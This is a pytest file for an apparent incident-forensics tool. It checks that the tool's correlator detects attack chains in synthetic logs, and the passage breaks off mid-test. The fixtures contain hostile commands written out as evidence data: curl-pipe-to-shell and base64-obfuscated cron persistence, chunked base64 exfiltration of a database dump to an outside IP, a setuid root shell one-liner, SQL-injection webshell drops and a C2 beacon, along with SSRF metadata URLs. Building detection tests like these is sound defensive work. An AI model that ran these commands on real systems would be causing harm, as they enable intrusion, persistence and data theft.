"""Automated tests for Witcher Forensics collectors, correlator, compliance, and API."""

from __future__ import annotations

import asyncio
import gzip
import io
import os
import tempfile
from pathlib import Path

from fastapi.testclient import TestClient

from backend.app import app
import backend.app as app_module
from backend.engine.ai_scorer import (
    _decode_json_stream_or_multi,
    _extract_json_payload,
    redact_sensitive_text,
    reset_runtime_ai_config,
    score_nodes_with_ai,
    validate_ai_base_url,
)
from backend.engine.correlator import build_forensic_graph
from backend.engine.models import GraphNode, KillChainStage, NodeType, TrustZone
from backend.storage import WitcherStore
from collector.witcher_collect import DockerInspector, parse_sections, sha256_text
from harness.run_eval import build_synthetic_docker_tar


def test_parse_sections():
    raw = "===WITCHER_META===\nhost1\n===WITCHER_AUTH===\nline1\n"
    sec = parse_sections(raw)
    assert sec["META"] == "host1"
    assert sec["AUTH"] == "line1"


def test_redact_sensitive_text():
    sample = "Authorization: Bearer abc123SECRET token=xyz999 admin@corp.local"
    cleaned = redact_sensitive_text(sample)
    assert "abc123SECRET" not in cleaned
    assert "xyz999" not in cleaned
    assert "admin@corp.local" not in cleaned


def test_docker_inspector():
    tar_bytes = build_synthetic_docker_tar()
    res = asyncio.run(DockerInspector(tar_bytes=tar_bytes, image_name="test:v1").collect())
    assert res["bytes_dropped_on_target"] == 0
    kinds = {f["kind"] for f in res["docker"]["findings"]}
    assert "suid_binary_added" in kinds
    assert "suspicious_layer_file" in kinds


def test_api_end_to_end():
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "api_test.db")
        app_module.STORE = None
        try:
            _run_api_end_to_end()
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def _run_api_end_to_end():
    with TestClient(app) as client:
        h = client.get("/api/health")
        assert h.status_code == 200
        assert h.json()["status"] == "ok"

        cases = client.get("/api/cases").json()
        assert len(cases) >= 2
        ids = {c["case_id"] for c in cases}
        assert "INC-204" in ids and "INC-205" in ids
        cid = "INC-204"

        shop_graph = client.get("/api/cases/INC-205/graph").json()
        assert shop_graph["noise_count"] >= 1500
        assert any(n.get("is_grouped_attempts") and n.get("attempt_count") == 35 for n in shop_graph["nodes"])

        graph = client.get(f"/api/cases/{cid}/graph").json()
        assert graph["bytes_dropped_on_target"] == 0
        assert len(graph["nodes"]) >= 5
        stages = [ev["stage"] for ev in graph["timeline"]]
        assert stages[0] == "Initial Access"
        assert stages.index("Privilege Escalation") > stages.index("Post-Exploit")
        assert stages[-1] == "Covering Tracks"

        q = client.post(f"/api/cases/{cid}/query", json={"query": "shortest_path_to_root"}).json()
        assert len(q["matched_node_ids"]) >= 4

        comp = client.get(f"/api/cases/{cid}/compliance").json()
        assert comp["gaps_remaining"] >= 1

        # Fake demo-local SSH live probe must be rejected (no false Comply)
        bad_rev = client.post(
            f"/api/cases/{cid}/compliance/reverify",
            json={"control_id": "BI PBI-23/6", "host": "demo-local"},
        )
        assert bad_rev.status_code == 400

        # Manual Attestation records explicit manual verification mode
        att = client.post(
            f"/api/cases/{cid}/compliance/attest",
            json={"control_id": "BI PBI-23/6", "status": "Comply", "analyst_note": "Removed via console"},
        )
        assert att.status_code == 200
        bi_ctrl = next(c for c in att.json()["compliance"]["controls"] if c["control_id"] == "BI PBI-23/6")
        assert bi_ctrl["status"] == "Comply"
        assert bi_ctrl["verification_mode"] == "manual"

        # Markdown + HTML + PDF report export includes NIST SP 800-86 sections, verification mode & %PDF header
        rep = client.get(f"/api/cases/{cid}/report")
        assert rep.status_code == 200
        md_text = rep.json()["markdown"]
        assert "[DEMO FIXTURE]" in md_text
        assert "1. Executive Summary" in md_text
        assert "NIST SP 800-86" in md_text
        assert "manual" in md_text
        assert "<html" in rep.json().get("html", "").lower()

        pdf_resp = client.post(
            f"/api/cases/{cid}/report/pdf",
            json={"tlp": "TLP:RED", "lead_analyst": "D. Pratama", "ciso_reviewer": "B. Santoso"},
        )
        assert pdf_resp.status_code == 200
        assert pdf_resp.headers["content-type"].startswith("application/pdf")
        assert pdf_resp.content.startswith(b"%PDF-")


def test_streaming_gzip_log_upload():
    lines = []
    for i in range(4000):
        lines.append(f'203.0.113.10 - - [23/Dec/2026:05:00:{i%60:02d} +0000] "GET /static/app.js HTTP/1.1" 200 1024')
    for i in range(5000):
        lines.append(f'45.155.1.{(i%50)+1} - - [23/Dec/2026:05:01:{i%60:02d} +0000] "GET /.env HTTP/1.1" 404 162')
    lines.append('198.51.100.88 - - [23/Dec/2026:05:02:01 +0000] "GET /admin/../../etc/passwd HTTP/1.1" 403 300')
    lines.append('198.51.100.88 - - [23/Dec/2026:05:02:02 +0000] "GET /api/..%2f..%2fetc/hosts HTTP/1.1" 403 300')
    lines.append('198.51.100.88 - - [23/Dec/2026:05:02:30 +0000] "POST /api/upload.php HTTP/1.1" 200 512')

    gz_buf = io.BytesIO()
    with gzip.GzipFile(fileobj=gz_buf, mode="wb") as gf:
        gf.write("\n".join(lines).encode("utf-8"))
    gz_buf.seek(0)

    auth_bytes = b"2026-12-23T05:03:10Z big-shop pkexec[7700]: uid=33 euid=0 ruid=33\n"

    with TestClient(app) as client:
        resp = client.post(
            "/api/collect/logs-upload",
            data={"host": "big-shop.com", "case_hint": "big-shop.com upload.php"},
            files={
                "web_file": ("access.log.gz", gz_buf.getvalue(), "application/gzip"),
                "auth_file": ("auth.log", auth_bytes, "text/plain"),
            },
        )
        assert resp.status_code == 200
        g = resp.json()
        assert g["stream_stats"]["total_lines"] == 9004
        assert g["stream_stats"]["static_stripped"] == 4000
        assert g["noise_count"] >= 5000
        assert any("198.51.100.88" in n["label"] for n in g["nodes"])


def test_sqlite_persistence_and_ssrf_probes():
    with tempfile.TemporaryDirectory() as tmp:
        db = Path(tmp) / "test.db"
        store1 = WitcherStore(db_path=db)
        bundle = {
            "schema_version": "1.0",
            "collection_mode": "linux-ssh-zero-drop",
            "collected_at": "2026-12-23T06:00:00Z",
            "target_hosts": ["api-01"],
            "bytes_dropped_on_target": 0,
            "hosts": [{
                "host": "api-01",
                "sections": {
                    "WEB": 'FILE:/var/log/nginx/access.log\n10\t198.51.100.99 - - [23/Dec/2026:05:55:00 +0000] "GET /proxy?url=http://169.254.169.254/latest/meta-data HTTP/1.1" 200 412',
                    "WEB_ERROR": "ERRFILE:/var/log/nginx/error.log\n42\tsh: 1: /tmp/.x: not found",
                    "DELETED_EXE": "lrwxrwxrwx 1 www-data www-data 0 Dec 23 05:56 /proc/9012/exe -> /tmp/.x (deleted)",
                    "SSH_KEYS": "KEYFILE:/root/.ssh/authorized_keys\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5 attacker@evil",
                },
            }],
            "manifest": {"api-01:web": sha256_text("ssrf")},
        }
        g = asyncio.run(build_forensic_graph(bundle, case_id="PERSIST-1"))
        store1.save_case(g)

        store2 = WitcherStore(db_path=db)
        loaded = store2.get_case("PERSIST-1")
        assert loaded is not None
        labels = " ".join(n.label for n in loaded.nodes)
        assert "198.51.100.99" in labels
        assert "deleted exe (pid 9012)" in labels
        assert "RCE stderr in error.log" in labels


def test_optional_api_token_guard():
    os.environ["WITCHER_API_TOKEN"] = "secret-ciso-token"
    try:
        with TestClient(app) as client:
            unauth = client.get("/api/cases")
            assert unauth.status_code == 401
            bad = client.get("/api/cases", headers={"Authorization": "Bearer wrong"})
            assert bad.status_code == 403
            ok = client.get("/api/cases", headers={"Authorization": "Bearer secret-ciso-token"})
            assert ok.status_code == 200
    finally:
        os.environ.pop("WITCHER_API_TOKEN", None)


def test_ai_config_ssrf_and_rescore():
    reset_runtime_ai_config()
    # SSRF guard blocks metadata, credentialed URLs, and self-referential/infra loopback ports
    for bad_url in (
        "http://169.254.169.254/latest/meta-data",
        "file:///etc/passwd",
        "http://user:pass@api.openai.com/v1",
        "http://127.0.0.1:8000/v1",
        "http://127.0.0.1:6379/v1",
    ):
        try:
            validate_ai_base_url(bad_url, "openai")
            raise AssertionError(f"Expected SSRF error for {bad_url}")
        except ValueError:
            pass

    parsed = _extract_json_payload('```json\n[{"id": "n1", "relevance": 0.91}]\n```')
    assert isinstance(parsed, list) and parsed[0]["id"] == "n1"

    # Extra-data recovery: two concatenated JSON objects or trailing braces must not fail
    parsed_multi = _extract_json_payload('{"ok": true, "engine": "witcher-test"}{"usage": 1}')
    assert parsed_multi["ok"] is True

    concat_http = _decode_json_stream_or_multi(
        '{"choices":[{"message":{"content":"{\\"ok\\":true}"}}]}{\"usage\":{\"total_tokens\":5}}',
        "openai",
    )
    assert concat_http["choices"][0]["message"]["content"] == '{"ok":true}'

    sse_http = _decode_json_stream_or_multi(
        'data: {"choices":[{"delta":{"content":"{\\"ok\\": "}}]}\n\ndata: {"choices":[{"delta":{"content":"true}"}}]}\n\ndata: [DONE]\n',
        "openai",
    )
    assert sse_http["choices"][0]["message"]["content"] == '{"ok": true}'

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "ai_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                cfg0 = client.get("/api/ai/config").json()
                assert cfg0["provider"] == "heuristic"
                assert cfg0["has_api_key"] is False

                saved = client.post(
                    "/api/ai/config",
                    json={
                        "provider": "openai",
                        "base_url": "https://openrouter.ai/api/v1",
                        "api_key": "sk-or-test-secret-9876",
                        "model": "openai/gpt-4o-mini",
                        "noise_threshold": 0.75,
                    },
                )
                assert saved.status_code == 200
                body = saved.json()
                assert body["has_api_key"] is True
                assert "9876" in body["api_key_preview"]
                assert "sk-or-test-secret-9876" not in str(body)
                assert body["mode"] == "external_cloud"

                # Updating model without resending api_key preserves the stored in-memory key
                saved2 = client.post(
                    "/api/ai/config",
                    json={"provider": "openai", "base_url": "https://openrouter.ai/api/v1", "model": "anthropic/claude-3.5-sonnet"},
                ).json()
                assert saved2["has_api_key"] is True
                assert saved2["model"] == "anthropic/claude-3.5-sonnet"

                # Heuristic test connection works offline
                client.post("/api/ai/config", json={"provider": "heuristic"})
                t_res = client.post("/api/ai/test", json={"provider": "heuristic"}).json()
                assert t_res["ok"] is True

                m_res = client.post("/api/ai/models", json={"provider": "heuristic"}).json()
                assert m_res["models"][0]["id"] == "heuristic-v1"

                # Re-score INC-205 preserves 1500+ noise floor while keeping evidence untouched
                rescore = client.post("/api/cases/INC-205/rescore")
                assert rescore.status_code == 200
                rs = rescore.json()
                assert rs["summary"]["rescored_nodes"] >= 5
                assert rs["graph"]["noise_count"] >= 1500
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None
            reset_runtime_ai_config()


def test_ai_critical_safety_floor(monkeypatch):
    import backend.engine.ai_scorer as scorer

    reset_runtime_ai_config()
    scorer.update_ai_config(
        provider="openai",
        base_url="https://api.openai.com/v1",
        api_key="sk-test-floor",
        model="gpt-4o-mini",
    )

    async def fake_query_llm(**kwargs):
        return '[{"id": "cj", "relevance": 0.42, "rationale": "Under-scored by model."}, {"id": "pe", "relevance": 0.65, "rationale": "Pkexec trace."}]'

    monkeypatch.setattr(scorer, "_query_llm", fake_query_llm)
    try:
        nodes = [
            GraphNode(
                id="cj",
                label="root (uid=0)",
                node_type=NodeType.USER_ACCOUNT,
                trust_zone=TrustZone.IMPACT,
                stage=KillChainStage.PRIVILEGE_ESCALATION,
                is_crown_jewel=True,
            ),
            GraphNode(
                id="pe",
                label="pkexec",
                node_type=NodeType.PROCESS,
                trust_zone=TrustZone.PRIVILEGE,
                stage=KillChainStage.PRIVILEGE_ESCALATION,
            ),
        ]
        scored = asyncio.run(score_nodes_with_ai(nodes, noise_threshold=0.75))
        assert scored[0].relevance >= 0.96 and scored[0].is_noise is False
        assert scored[1].relevance >= 0.93 and scored[1].is_noise is False
        assert scored[0].scored_by == "openai:gpt-4o-mini"
    finally:
        reset_runtime_ai_config()


def test_sysmon_linux_and_nginx_temporal_correlation():
    web_log = "\n".join([
        '203.0.113.71 - - [2026-12-23 09:00:02.219 UTC] "GET /robots.txt HTTP/2.0" 403 4196 "-" "curl/8.5.0" request_time=0.3',
        '198.51.100.23 - - [2026-12-23 09:12:04.000 UTC] "POST /api/session HTTP/2.0" 401 1159 "-" "python-requests/2.x"',
        '198.51.100.23 - - [2026-12-23 09:14:02.000 UTC] "POST /api/media/upload HTTP/2.0" 201 1149 "-" "Mozilla/5.0"',
        '198.51.100.23 - - [2026-12-23 09:15:40.000 UTC] "GET /api/internal/health HTTP/2.0" 403 978 "-" "python-requests/2.x"',
    ]).encode("utf-8")

    sysmon_log = "\n".join([
        '{"UtcTime":"2026-12-23 09:00:02.199","EventID":1,"EventType":"ProcessCreate","Computer":"WEB-LNX-01.test-corp.id","User":"root","ProcessId":10415,"Image":"/usr/bin/bash","CommandLine":"/bin/bash /opt/maintenance/rotate_logs.sh"}',
        '{"UtcTime":"2026-12-23 09:14:02.300","EventID":1,"EventType":"ProcessCreate","Computer":"WEB-LNX-01.test-corp.id","User":"www-data","ProcessId":7312,"Image":"/usr/bin/bash","CommandLine":"/bin/bash -c \'id; hostname; getent hosts finance.test-corp.id\'","ParentProcessId":1842,"ParentImage":"/usr/sbin/nginx"}',
        '{"UtcTime":"2026-12-23 09:14:03.100","EventID":1,"EventType":"ProcessCreate","Computer":"WEB-LNX-01.test-corp.id","User":"www-data","ProcessId":7320,"Image":"/usr/bin/getent","CommandLine":"getent hosts finance.test-corp.id","ParentProcessId":7312,"ParentImage":"/usr/bin/bash"}',
        '{"UtcTime":"2026-12-23 09:14:03.400","EventID":3,"EventType":"NetworkConnect","Computer":"WEB-LNX-01.test-corp.id","User":"www-data","ProcessId":7312,"Image":"/usr/bin/bash","Protocol":"tcp","SourceIp":"10.20.10.15","DestinationIp":"10.20.30.25","DestinationHostname":"finance.test-corp.id","DestinationPort":443}',
        '{"UtcTime":"2026-12-23 09:14:08.200","EventID":1,"EventType":"ProcessCreate","Computer":"WEB-LNX-01.test-corp.id","User":"www-data","ProcessId":7331,"Image":"/usr/bin/ssh","CommandLine":"ssh -o BatchMode=yes finance.test-corp.id","ParentProcessId":7312,"ParentImage":"/usr/bin/bash"}',
    ]).encode("utf-8")

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "sysmon_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                resp = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "test-corp.id"},
                    files={
                        "web_file": ("webserver_linux_nginx.log", web_log, "text/plain"),
                        "auth_file": ("sysmon_linux.log", sysmon_log, "text/plain"),
                    },
                )
                assert resp.status_code == 200
                g = resp.json()
                labels = {n["label"]: n for n in g["nodes"]}
                assert "198.51.100.23" in labels
                assert "bash (pid 7312)" in labels
                assert "getent (pid 7320)" in labels
                assert "ssh (pid 7331)" in labels
                assert "10.20.30.25" in labels
                assert labels["10.20.30.25"]["is_crown_jewel"] is False
                assert g["timeline"] and len(g["timeline"]) >= 5
                assert len(g["choke_points"]) >= 1
                # Path query must fall back to lateral movement endpoints when no UID=0 crown jewel exists
                q = client.post(f"/api/cases/{g['case_id']}/query", json={"query": "shortest_path_to_root"}).json()
                assert len(q["matched_node_ids"]) >= 4

                # Delete case endpoint cleans up synthetic cases cleanly
                d_res = client.delete(f"/api/cases/{g['case_id']}")
                assert d_res.status_code == 200 and d_res.json()["deleted"] is True
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_p0_dfir_gaps_and_node_triage_persistence():
    bundle = {
        "schema_version": "1.0",
        "collection_mode": "linux-ssh-zero-drop",
        "collected_at": "2026-12-23T12:00:00Z",
        "target_hosts": ["app-prod"],
        "bytes_dropped_on_target": 0,
        "hosts": [{
            "host": "app-prod",
            "sections": {
                "WEB": 'FILE:/var/log/nginx/access.log\n10\t198.51.100.55 - - [23/Dec/2026:11:50:00 +0000] "POST /graphql HTTP/1.1" 200 840',
                "AUTH": "5\tDec 23 11:51:02 app-prod sshd[1021]: Accepted publickey for deploy from 198.51.100.55 port 52100\n9\tDec 23 11:52:10 app-prod useradd[1150]: new user: name=svc_backup, UID=0, GID=0",
                "PROC": "2210 1 nginx www-data python3 -c \"import socket,os;os.system('id')\" 11:50:04",
                "PERSISTENCE": "UNIT:/etc/cron.d/backup\n* * * * * root curl -s http://198.51.100.55/b | sh",
                "HISTORY": "HIST:/home/deploy/.bash_history\n1\tunset HISTFILE\n2\tchmod +s /tmp/.sh",
            },
        }],
        "manifest": {"app-prod:web": "abc"},
    }
    g = asyncio.run(build_forensic_graph(bundle, case_id="STRESS-1"))
    labels = {n.label for n in g.nodes}
    assert "python revshell" in labels
    assert "user: svc_backup" in labels
    assert "chmod +s (.sh)" in labels
    assert "history evasion" in labels
    assert "backup" in labels
    assert len(g.edges) >= 4
    assert g.narrative and "Chain" in g.narrative

    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "narrative_test.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                reloaded = client.get("/api/cases/INC-204/graph").json()
                assert reloaded.get("narrative") and "Chain" in reloaded["narrative"]
                rep = client.get("/api/cases/INC-204/report").json()["markdown"]
                assert "Incident Story" in rep

                # Verify compliance verified_at timestamps stay deterministic across reads & override undo works
                c1 = client.get("/api/cases/INC-204/compliance").json()
                ts_ojk = next(c["verified_at"] for c in c1["controls"] if c["control_id"] == "OJK POJK-11")
                assert ts_ojk == "02:16:05Z"
                client.post("/api/cases/INC-204/compliance/attest", json={"control_id": "BI PBI-23/6", "status": "Comply", "analyst_note": "Patched"})
                undone = client.delete("/api/cases/INC-204/compliance/override/BI PBI-23/6")
                assert undone.status_code == 200
                bi_ctrl = next(c for c in undone.json()["compliance"]["controls"] if c["control_id"] == "BI PBI-23/6")
                assert bi_ctrl["status"] == "Gap Found"

                # Security hardening regressions: demo delete guard, server key_path disabled, SSH metadata target blocked
                del_demo = client.delete("/api/cases/INC-204")
                assert del_demo.status_code == 400

                ssh_meta = client.post("/api/collect/ssh", json={"hosts": ["169.254.169.254"]})
                assert ssh_meta.status_code == 400

                ssh_key = client.post("/api/collect/ssh", json={"hosts": ["10.0.0.5"], "key_path": "/etc/passwd"})
                assert ssh_key.status_code == 400

                # Report Markdown table cells neutralize pipes and newlines from untrusted inputs
                client.post("/api/cases/INC-204/compliance/attest", json={"control_id": "BI PBI-23/6", "status": "Comply", "analyst_note": "bad | pipe\nnewline `bt`"})
                rep2 = client.get("/api/cases/INC-204/report").json()["markdown"]
                assert "bad \\| pipe newline 'bt'" in rep2

                # Batch 1: Dynamic SSH compliance probe binds case-specific artifact on INC-205 (shop-sync, not helper.service)
                c205 = client.get("/api/cases/INC-205/compliance").json()
                bi205 = next(c for c in c205["controls"] if c["control_id"] == "BI PBI-23/6")
                assert "shop-sync" in bi205.get("probe_cmd_hint", "")
                assert "helper.service" not in bi205.get("probe_cmd_hint", "")

                # Batch 1: Node verdict transitions (contained / benign_fp / unreviewed) + report stamping
                target_nid = next(n["id"] for n in reloaded["nodes"] if not n["is_noise"])
                v1 = client.post(
                    f"/api/cases/INC-204/nodes/{target_nid}/verdict",
                    json={"verdict": "contained", "analyst_note": "Killed PID & blocked IP"},
                )
                assert v1.status_code == 200
                vn1 = next(n for n in v1.json()["graph"]["nodes"] if n["id"] == target_nid)
                assert vn1["triage_status"] == "contained"
                rep3 = client.get("/api/cases/INC-204/report").json()["markdown"]
                assert "[Verdict: contained]" in rep3 and "Killed PID & blocked IP" in rep3

                v2 = client.post(
                    f"/api/cases/INC-204/nodes/{target_nid}/verdict",
                    json={"verdict": "benign_fp", "analyst_note": "Routine scanner test"},
                )
                assert v2.status_code == 200
                vn2 = next(n for n in v2.json()["graph"]["nodes"] if n["id"] == target_nid)
                assert vn2["is_noise"] is True and vn2["triage_status"] == "benign_fp"

                v3 = client.post(
                    f"/api/cases/INC-204/nodes/{target_nid}/verdict",
                    json={"verdict": "unreviewed", "analyst_note": ""},
                )
                assert v3.status_code == 200
                vn3 = next(n for n in v3.json()["graph"]["nodes"] if n["id"] == target_nid)
                assert vn3["is_noise"] is False and vn3["relevance"] >= 0.75
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_multistage_sqli_sudo_pivot_privesc_and_chunked_exfil():
    """Verify SQLi INTO OUTFILE, denied vs valid sudo pivot, capability/su privesc, obfuscated cron, and chunked base64 exfil."""
    bundle = {
        "collected_at": "2026-12-24T01:15:00Z",
        "collection_mode": "zero-drop",
        "bytes_dropped_on_target": 0,
        "target_hosts": ["prod-db-01"],
        "manifest": {"prod-db-01:web": sha256_text("w"), "prod-db-01:auth": sha256_text("a")},
        "hosts": [{
            "host": "prod-db-01",
            "sections": {
                "WEB": 'FILE:/var/log/nginx/access.log\n198.51.100.77 - - [24/Dec/2026:01:04:18 +0000] "GET /api/products?id=1%20UNION%20SELECT%201%20INTO%20OUTFILE%20%27/var/www/html/.thumb.php%27 HTTP/1.1" 200 1840 "-" "sqlmap/1.8"',
                "WEBROOT": "2026-12-24T01:04:18Z|68|/var/www/html/.thumb.php",
                "AUTH": "\n".join([
                    "2026-12-24T01:06:10Z prod-db-01 sudo[4101]: www-data : command not allowed ; TTY=pts/0 ; USER=root ; COMMAND=/bin/cat /etc/shadow",
                    "2026-12-24T01:06:42Z prod-db-01 sudo[4118]: www-data : TTY=pts/0 ; USER=svc_ops ; COMMAND=/usr/local/bin/ops-sync --shell",
                    "2026-12-24T01:09:15Z prod-db-01 su[4309]: (to root) svc_ops on pts/1",
                ]),
                "HISTORY": "\n".join([
                    "HIST:/home/svc_ops/.bash_history",
                    "getcap -r / 2>/dev/null",
                    "/usr/bin/python3.11 -c 'import os; os.setuid(0); os.system(\"/bin/bash -p\")'",
                    "HIST:/root/.bash_history",
                    "mysqldump -u root --all-databases > /dev/shm/.dump.sql",
                    "split -b 4096 /dev/shm/.dump.sql /dev/shm/.c_",
                    "for f in /dev/shm/.c_*; do curl -sk -X POST https://203.0.113.88:8443/collect -d chunk=$(base64 -w0 $f); done",
                ]),
                "PERSISTENCE": "UNIT:/var/spool/cron/crontabs/root\n*/15 * * * * bash -c \"$(echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjg4Ojg0NDMvYiB8IHNo | base64 -d)\"",
            },
        }],
    }
    graph = asyncio.run(build_forensic_graph(bundle, case_id="EXFIL-TEST", noise_threshold=0.75))
    node_ids = {n.id for n in graph.nodes}
    by_id = {n.id: n for n in graph.nodes}

    # Denied sudo[4101] must NOT falsely trigger root privesc
    assert "privesc:prod-db-01:sudo:4101" not in node_ids
    assert "userpivot:prod-db-01:svc_ops" in node_ids
    assert "histprivesc:prod-db-01" in node_ids
    assert "privesc:prod-db-01:su:4309" in node_ids
    assert "uid0:prod-db-01" in node_ids

    # Exfiltration stage & sink IP must be recognized as Exfiltration (not Lateral Movement)
    assert "histexfil:prod-db-01" in node_ids
    assert "exfil:prod-db-01:203.0.113.88" in node_ids
    assert by_id["exfil:prod-db-01:203.0.113.88"].stage == KillChainStage.EXFILTRATION
    assert by_id["persist:prod-db-01:root"].label == "crontab:root"
    assert any(e.label == "SQLI_OUTFILE:200" for e in graph.edges)
    assert any(e.label.startswith("EXFIL_DATA") for e in graph.edges)

    # GRC, ISO 27037/27042/27043 & BI/OJK SLA verification
    from backend.compliance.evaluator import evaluate_compliance
    from backend.report import ReportOptions, generate_html_report, generate_markdown_report, generate_pdf_report

    comp = evaluate_compliance(graph)
    by_id_ctrl = {c.control_id: c for c in comp.controls}
    assert by_id_ctrl["OJK SEOJK-29 SLA"].status.value == "Action Needed"
    assert by_id_ctrl["BI PBI-2/2024 SLA"].status.value == "Action Needed"

    opts = ReportOptions(
        tlp="TLP:RED",
        bi_notice_ref="BI-KKS-2026-09 @ 01:40Z",
        ojk_notice_ref="OJK-SIPENA-12 @ 02:10Z",
        service_criticality="Tier-1 Critical (Core & Payment)",
        downtime_minutes="12m Service Degradation",
        data_exposure="Confirmed Exposed (PII & Transactional)",
    )
    md = generate_markdown_report(graph, comp, opts)
    html_doc = generate_html_report(graph, comp, opts)
    assert "BI-KKS-2026-09 @ 01:40Z" in md and "OJK-SIPENA-12 @ 02:10Z" in md
    assert "ISO/IEC 27042 Scope" in html_doc and "CoC-01" in html_doc and "CAPA-01" in html_doc
    assert "\u2014" not in md and "\u2014" not in html_doc
    pdf_bytes = generate_pdf_report(graph, comp, opts)
    assert pdf_bytes.startswith(b"%PDF-")


def test_smart_upload_auto_detects_host_and_multi_files():
    """Verify /api/collect/logs-upload auto-detects host and classifies mixed logs via unified `files` field."""
    web_bytes = (
        '198.51.100.23 - - [23/Dec/2026:09:14:02 +0000] "POST /api/media/upload HTTP/2.0" 201 1149 "-" "Mozilla/5.0" host=edge-shop.id\n'
    ).encode("utf-8")
    sysmon_bytes = (
        '{"UtcTime":"2026-12-23 09:14:03.400","EventID":1,"EventType":"ProcessCreate","Computer":"WEB-LNX-01.edge-shop.id","User":"www-data","ProcessId":7312,"Image":"/usr/bin/bash","CommandLine":"/bin/bash -c whoami","ParentProcessId":1020,"ParentImage":"/usr/sbin/nginx"}\n'
    ).encode("utf-8")
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "smart_upload.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                resp = client.post(
                    "/api/collect/logs-upload",
                    data={"host": "auto"},
                    files=[
                        ("files", ("random_nginx.log", web_bytes, "text/plain")),
                        ("files", ("random_sysmon.log", sysmon_bytes, "text/plain")),
                    ],
                )
                assert resp.status_code == 200
                g = resp.json()
                assert "edge-shop.id" in g["target_hosts"]
                assert any("198.51.100.23" in n["label"] for n in g["nodes"])
                assert any("bash (pid 7312)" in n["label"] for n in g["nodes"])

                # AI Copilot, Multi-layer Deobfuscator, and Executive Brief endpoints
                from backend.engine.ai_copilot import multi_layer_deobfuscate

                layers = multi_layer_deobfuscate(
                    "GET /api/products?id=1%20UNION%20SELECT%201%2C%22aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNz%22 HTTP/1.1"
                )
                assert any("URL Decode" in l["layer"] for l in layers)
                assert any("import socket,subprocess" in l["output"] for l in layers)

                ask_resp = client.post(
                    f"/api/cases/{g['case_id']}/ask",
                    json={"question": "What happened with bash or 198.51.100.23?"},
                )
                assert ask_resp.status_code == 200
                ask_data = ask_resp.json()
                assert ask_data["answer"] and len(ask_data["citations"]) >= 1
                assert ask_data["next_pivots"]

                nid = g["nodes"][0]["id"]
                exp_resp = client.post(f"/api/cases/{g['case_id']}/nodes/{nid}/explain")
                assert exp_resp.status_code == 200
                assert exp_resp.json()["plain_summary"] and exp_resp.json()["behavior_steps"]

                brief_resp = client.post(f"/api/cases/{g['case_id']}/ai-brief")
                assert brief_resp.status_code == 200
                assert "edge-shop.id" in brief_resp.json()["executive_brief"]

                client.delete(f"/api/cases/{g['case_id']}")
        finally:
            os.environ.pop("WITCHER_DB_PATH", None)
            app_module.STORE = None


def test_counter_opsec_timestomp_memfd_and_masquerade():
    """Verify counter-OpSec telemetry parsing detects timestomped webshells, memfd executables, and argv masquerading."""
    import asyncio
    from backend.engine.correlator import build_forensic_graph

    bundle = {
        "collection_mode": "linux-ssh",
        "target_hosts": ["prod-app-01"],
        "hosts": [
            {
                "host": "prod-app-01",
                "sections": {
                    "WEBROOT": "2020-01-01T00:00:00Z|2026-12-24T01:10:00Z|4096|/var/www/html/.cache.php",
                    "DELETED_EXE": "/proc/9102/exe -> memfd:payload (deleted)",
                    "MASQUERADE": "9102|[kworker/u8:1]|/tmp/.x86_implant|[kworker/u8:1]",
                    "MEM_RWX": "/proc/9102/maps:7f000000-7f004000 rwxp anon_rwxp_maps=3",
                    "PERSISTENCE": "UNIT:/etc/pam.d/common-auth\nauth optional pam_exec.so /tmp/.x86_implant",
                },
            }
        ],
    }
    graph = asyncio.run(build_forensic_graph(bundle, title="Counter-OpSec Validation"))
    joined_titles = " ".join(f"{n.label} {n.subtitle}" for n in graph.nodes)
    assert "timestomp" in joined_titles.lower()
    assert "memfd" in joined_titles.lower()
    assert "masq:" in joined_titles.lower()
    assert "rwxp" in joined_titles.lower()
    assert any("T1070.006" in n.ttp.mitre for n in graph.nodes)
    assert any("T1620" in n.ttp.mitre for n in graph.nodes)
    assert any("T1556" in n.ttp.mitre for n in graph.nodes)


def test_hybrid_ip_rating_beacon_and_cross_case_relations():
    """Verify behavioral C2 scoring (resilient to AbuseIPDB=0% clean redirectors) and cross-case /24 relations."""
    with tempfile.TemporaryDirectory() as tmp:
        os.environ["WITCHER_DB_PATH"] = str(Path(tmp) / "relations.db")
        app_module.STORE = None
        try:
            with TestClient(app) as client:
                c1 = client.post(
                    "/api/collect/logs",
                    json={
                        "host": "web-a",
                        "title": "Campaign Case 1",
                        "web_log": '198.51.100.44 - - [24/Dec/2026:01:00:00 +0000] "GET /api/items?id=1%20UNION%20SELECT%201 HTTP/1.1" 200 500 "-" "curl"',
                        "auth_log": (
                            '{"UtcTime":"2026-12-24 01:05:00.000","EventID":1,"EventType":"ProcessCreate","Computer":"web-a","User":"root","ProcessId":4100,"Image":"/usr/bin/curl","CommandLine":"curl -sk https://203.0.113.88:8443/beacon && base64 -d","ParentProcessId":1000,"ParentImage":"/bin/sh"}\n'
                            '{"UtcTime":"2026-12-24 01:05:05.000","EventID":3,"EventType":"NetworkConnect","Computer":"web-a","User":"root","ProcessId":4100,"Image":"/usr/bin/curl","DestinationIp":"203.0.113.88","DestinationPort":8443,"DestinationHostname":"c2.evil.top"}'
                        ),
                    },
                )
                assert c1.status_code == 200
                id1 = c1.json()["case_id"]

                c2 = client.post(
                    "/api/collect/logs",
                    json={
                        "host": "web-b",
                        "title": "Campaign Case 2",
